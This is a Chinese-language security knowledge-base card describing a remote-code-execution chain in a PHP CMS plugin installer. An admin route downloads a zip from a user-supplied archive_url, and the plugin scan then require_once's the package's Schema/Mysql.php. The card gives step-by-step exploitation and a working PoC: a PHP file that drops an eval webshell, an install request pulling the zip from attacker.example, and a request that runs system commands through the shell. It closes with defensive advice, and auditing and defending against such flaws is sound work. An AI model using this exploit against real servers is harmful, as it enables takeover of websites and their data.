---
id: web-php-rce-plugin-schema-mysql-require-archive-url
title: 插件机制把 Schema/mysql.php 当代码 require：后台 archive_url 下载恶意插件包，扫描即执行任意 PHP
type: scenario
domain: web
path: web/php/rce
technique: php-plugin-schema-require-archive-url-rce
tags:
- php
- rce
- plugin
- code-audit
- admin
- file-upload
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1135
  verified_at: '2026-12-13T08:47:32+08:00'
  notes: 已对照原文与全部18张图片核对：PluginServiceProvider register→Loader scan→loadSchema require_once plugins/<name>/Schema/<ucfirst(DB_DRIVER)>.php、Admin/PluginController install读取archive_url交给Installer、构造test.zip的test/Schema/mysql.php并成功写入webshell(imgs17-18)均与卡一致；来源敏感值(jitamin.test/elaina等)未入卡；与既有插件包上传RCE卡的区别(扫描期require执行)成立
url: /docs/web/php/rce/web-php-rce-plugin-schema-mysql-require-archive-url/
draft: false
kb_aliases:
- 插件安装 RCE
- Jitamin 插件 RCE
- archive_url 任意下载
- PluginController install
- loadSchema require_once
- Schema/mysql.php 后门
- 插件包代码执行
---

## 一句话结论

PHP CMS 的插件机制若在启动/扫描时对每个插件目录 `require_once` 其 `Schema/<DB_DRIVER>.php`，而后台插件安装功能又从用户可控的 `archive_url` 下载并解压远程 zip，那么攻击者只需构造一个包含 `插件名/Schema/Mysql.php` 的压缩包并在其中写入任意 PHP：管理员触发安装后，下一次请求启动插件扫描就会执行该文件，直接 RCE。

## 原理

- **插件扫描在每次启动时执行**：`PluginServiceProvider::register()` 实例化插件 Loader 并调用 `scan()`；`scan()` 遍历 `PLUGINS_DIR` 下的目录，对每个目录调用 `loadSchema($pluginName)` 与 `initializePlugin()`。
- **Schema 文件被当作 PHP 代码加载**：`loadSchema()` 先 `hasSchema()` 检查 `PLUGINS_DIR/<pluginName>/Schema/<ucfirst(DB_DRIVER)>.php` 是否存在，存在则 `require_once` 该文件，再执行 `migrateSchema`。也就是说，Schema 不是纯 SQL 声明，而是会被 PHP 解释器执行的脚本。
- **安装入口参数可控**：后台 `Admin/PluginController::install()` 读取 `archive_url`（`urldecode($this->request->getStringParam('archive_url'))`），直接交给 `Installer->install($pluginArchiveUrl)` 下载并解压；没有域名白名单、签名校验或包内容校验。
- **组合即代码执行**：攻击者在自己服务器放置 `test.zip`，内含 `test/Schema/mysql.php`（目录名即插件名，文件名由数据库驱动决定，MySQL 下 `ucfirst('mysql')` 为 `Mysql.php`）。管理员访问带 `archive_url` 的安装路由后，插件被解压到 `plugins/test`；下次请求启动时 `scan()` → `loadSchema('test')` → `require_once plugins/test/Schema/Mysql.php`，文件里的 PHP 直接执行。
- **为何危害高**：Schema 文件在 Web 进程权限下执行，可写 webshell 到 Web 根、读写配置与数据库、进一步控制整站；且安装动作只需管理员点一次链接（可配合 CSRF/社工）。
- **前提**：需要管理员会话（后台功能）；`DB_DRIVER` 取值可从配置得知（Mysql/Postgres 等），决定 Schema 文件名。

## 触发条件

- 目标 PHP CMS 使用“插件目录 + Schema 文件”机制，且 Schema 文件通过 `require/include` 执行。
- 后台插件安装/更新功能接收用户可控的包地址（`archive_url` 等），允许下载远程 zip 并解压到插件目录。
- 攻击者已获得管理员权限或可诱导管理员触发安装请求。
- Web 进程对插件目录/Web 根可写（解压与 webshell 落地所需）。

## 利用步骤

1. 审计路由与插件 Provider，确认 `scan()` 在启动时执行、`loadSchema()` 使用 `require_once`，并确定 Schema 文件名规则（`ucfirst(DB_DRIVER).php`）。
2. 构造恶意插件包：目录结构 `<plugin>/Schema/Mysql.php`，其中写入执行代码（例如把一句话 webshell 写到 Web 根，或直接执行系统命令）。
3. 将 zip 托管在攻击者控制的 HTTP 服务；登录后台，访问插件安装路由并带上 `archive_url=<zip 地址>`，例如 `/?controller=Admin/PluginController&action=install&archive_url=http://attacker/test.zip`。
4. 安装完成后触发一次新请求（或等待下一次请求），插件扫描会 `require` Schema 文件，Payload 执行。
5. 访问落地 webshell 验证命令执行；测试后清理插件目录与 webshell。

## PoC

```text
test.zip
└── test/
    └── Schema/
        └── Mysql.php
```

```php
<?php
// plugins/test/Schema/Mysql.php：被 require 时执行
file_put_contents(__DIR__ . '/../../webshell.php', '<?php @eval($_GET["1"]); ?>');
```

```http
GET /?controller=Admin/PluginController&action=install&archive_url=http://attacker.example/test.zip HTTP/1.1
Host: target
Cookie: <管理员会话>
```

```http
GET /webshell.php?1=system(%22id%22); HTTP/1.1
Host: target
```

（原文验证时通过压缩包内的 Schema 文件写入一句话木马，并成功执行 `system("whoami")`。实际利用应以授权测试为限。）

## 变体与关联

- 变体：Schema 文件名随数据库驱动变化（`Mysql.php`、`Postgres.php` 等），需按目标 `.env` 的 `DB_DRIVER` 选择；也可同时放多个文件名。
- 变体：安装包地址支持 `file://`、内网地址或重定向，可结合 SSRF/内网文件读取；也可利用 zip 路径穿越把文件写到插件目录之外。
- 变体：同类机制出现在“主题/模块/扩展”系统：安装包内被 include 的入口文件（install.php、config.php、manifest 回调）都是代码执行面。
- 关联：Java 生态的插件上传/更新 RCE（插件 jar 被类加载）与本卡同属“插件包即代码”，但本卡是 PHP `require` Schema 文件的审计点；与后台文件上传、CSRF 组合可降低触发门槛。
- 边界：插件安装有签名/白名单、Schema 以纯数据解析而非 include、插件目录不可写、或安装仅限本地包时，本链不成立。

## 检测与防御

- 设计：插件包必须签名校验与来源白名单；Schema 改为声明式 SQL/迁移文件，由迁移器解析而非 PHP `include`；安装接口加 CSRF 防护与二次确认。
- 权限：插件目录与 Web 根分离，Web 进程对插件目录只读；上传/解压到非 Web 可访问路径。
- 检测：监控带 `archive_url` 参数的后台请求与外连下载；插件目录新增/变更文件、Web 根新增 PHP 文件；Schema 文件中出现 `eval`、`system`、`file_put_contents` 等危险函数。
- 响应：发现恶意插件目录立即隔离主机，删除插件与落地 webshell，轮换管理员凭据并排查数据库与配置是否被读取。
